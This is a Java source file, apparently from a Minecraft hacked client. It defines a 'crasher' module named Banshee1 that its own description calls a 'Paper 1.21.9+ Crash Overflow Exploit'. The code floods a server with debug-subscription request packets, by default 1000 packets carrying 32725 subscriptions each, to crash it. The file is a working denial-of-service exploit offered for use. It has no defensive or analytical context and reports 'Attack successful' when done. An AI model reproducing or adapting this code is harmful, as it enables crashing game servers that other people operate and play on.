package us.whitedev.crashers.impl;

import de.florianmichael.vialoadingbase.ViaLoadingBase;
import us.whitedev.crashers.Crasher;
import us.whitedev.gui.clickgui.ClickGui;
import us.whitedev.protocol.components.objects.DebugSubscription;
import us.whitedev.protocol.components.objects.SimpleDebugSubscription;
import us.whitedev.protocol.packets.PacketCodec;
import us.whitedev.protocol.packets.play.PacketDebugSubscriptionRequest;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

import java.util.HashSet;
import java.util.List;
import java.util.Set;

public class Banshee1 implements Crasher {
    private static final String METHOD_NAME = "Banshee1";
    private boolean enabled = false;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        int subs = Integer.parseInt(args[3]);

        setEnabled(true);
        msgHelper.sendMessage("Starting crashing with &f" + (ClickGui.IS_VISIBLE ? getName() : "******"), true);

        int protocol = ViaLoadingBase.getInstance().getTargetVersion().getVersion();
        if (protocol >= 773) {
            Set<DebugSubscription<?>> subscriptions = new HashSet<>();

            for (int i = 0; i < subs; i++) {
                subscriptions.add(new SimpleDebugSubscription(0));
            }

            PacketCodec.sendPacket(new PacketDebugSubscriptionRequest(subscriptions), packets);

            msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
        }else{
            msgHelper.sendMessage("To use " + getName() + " you must be using &cVersion 1.21.9+ (Protocol: 773+)&7, and your current protocol is &c" + protocol, true);
        }

        setEnabled(false);
    }

    @Override
    public String getName() {
        return METHOD_NAME;
    }

    @Override
    public boolean getEnabled() {
        return enabled;
    }

    @Override
    public void setEnabled(boolean bool) {
        this.enabled = bool;
    }

    @Override
    public List<OptionUtil> getOptions() {
        return List.of(
                new OptionUtil("Packets", OptionType.INTEGER),
                new OptionUtil("Subs", OptionType.INTEGER)
        );
    }

    @Override
    public String getArgsUsage() {
        return "packets[1000], subs[32725]";
    }

    @Override
    public String getDescription() {
        return "Paper 1.21.9+ Crash Overflow Exploit";
    }
}
